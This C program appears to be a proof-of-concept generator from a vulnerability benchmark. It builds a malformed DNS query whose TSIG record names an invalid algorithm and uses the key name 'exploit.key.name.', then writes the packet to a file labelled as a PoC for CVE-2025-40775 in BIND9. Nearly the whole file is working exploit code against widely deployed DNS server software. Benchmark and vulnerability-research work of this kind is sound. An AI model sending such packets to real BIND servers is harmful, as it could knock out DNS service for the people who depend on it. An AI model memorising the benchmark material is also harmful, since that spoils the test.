#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void put_u16be(uint8_t *out, uint16_t value) {
  out[0] = (uint8_t)(value >> 8);
  out[1] = (uint8_t)value;
}

static void put_u32be(uint8_t *out, uint32_t value) {
  out[0] = (uint8_t)(value >> 24);
  out[1] = (uint8_t)(value >> 16);
  out[2] = (uint8_t)(value >> 8);
  out[3] = (uint8_t)value;
}

static void put_u48be(uint8_t *out, uint64_t value) {
  for (size_t i = 0; i < 6; i++) {
    out[5 - i] = (uint8_t)(value >> (i * 8));
  }
}

static size_t put_dns_name(uint8_t *out, const char *name) {
  size_t position = 0;
  const char *label = name;

  while (*label != '\0') {
    const char *dot = strchr(label, '.');
    size_t length = dot != NULL ? (size_t)(dot - label) : strlen(label);
    if (length == 0 || length > 63) {
      fprintf(stderr, "invalid DNS label in %s\n", name);
      exit(1);
    }

    out[position++] = (uint8_t)length;
    memcpy(out + position, label, length);
    position += length;

    if (dot == NULL) {
      break;
    }
    label = dot + 1;
  }

  out[position++] = 0;
  return position;
}

static size_t append_question(uint8_t *message, size_t position,
                              const char *name, uint16_t type,
                              uint16_t record_class) {
  position += put_dns_name(message + position, name);
  put_u16be(message + position, type);
  position += 2;
  put_u16be(message + position, record_class);
  position += 2;
  return position;
}

int main(int argc, char **argv) {
  const char *output_path =
      argc > 1 ? argv[1] : "experiments/benchmarks/pocs/cve_2025_40775_bind9.dns";
  const uint16_t query_id = 0x3039;
  uint8_t message[512] = {0};
  uint8_t rdata[128] = {0};
  size_t position = 12;
  size_t rdata_length = 0;

  put_u16be(message + 0, query_id);
  put_u16be(message + 2, 0x0100); /* Standard query, recursion desired. */
  put_u16be(message + 4, 1);      /* One question. */
  put_u16be(message + 10, 1);     /* One additional TSIG record. */
  position = append_question(message, position, "example.com.", 1, 1);

  rdata_length += put_dns_name(rdata + rdata_length,
                               "invalid-algo-id-255.example.com.");
  put_u48be(rdata + rdata_length, 0);
  rdata_length += 6;
  put_u16be(rdata + rdata_length, 300); /* Fudge. */
  rdata_length += 2;
  put_u16be(rdata + rdata_length, 0); /* Empty MAC. */
  rdata_length += 2;
  put_u16be(rdata + rdata_length, query_id);
  rdata_length += 2;
  put_u16be(rdata + rdata_length, 0); /* No TSIG error or other data. */
  rdata_length += 2;
  put_u16be(rdata + rdata_length, 0);
  rdata_length += 2;

  position += put_dns_name(message + position, "exploit.key.name.");
  put_u16be(message + position, 250); /* TSIG. */
  position += 2;
  put_u16be(message + position, 255); /* ANY. */
  position += 2;
  put_u32be(message + position, 0);
  position += 4;
  put_u16be(message + position, (uint16_t)rdata_length);
  position += 2;
  memcpy(message + position, rdata, rdata_length);
  position += rdata_length;

  FILE *output = fopen(output_path, "wb");
  if (output == NULL) {
    perror(output_path);
    return 1;
  }
  if (fwrite(message, 1, position, output) != position) {
    fprintf(stderr, "short write to %s\n", output_path);
    fclose(output);
    return 1;
  }
  if (fclose(output) != 0) {
    perror(output_path);
    return 1;
  }

  printf("Wrote %zu-byte offline DNS/TSIG PoC to %s\n", position,
         output_path);
  return 0;
}
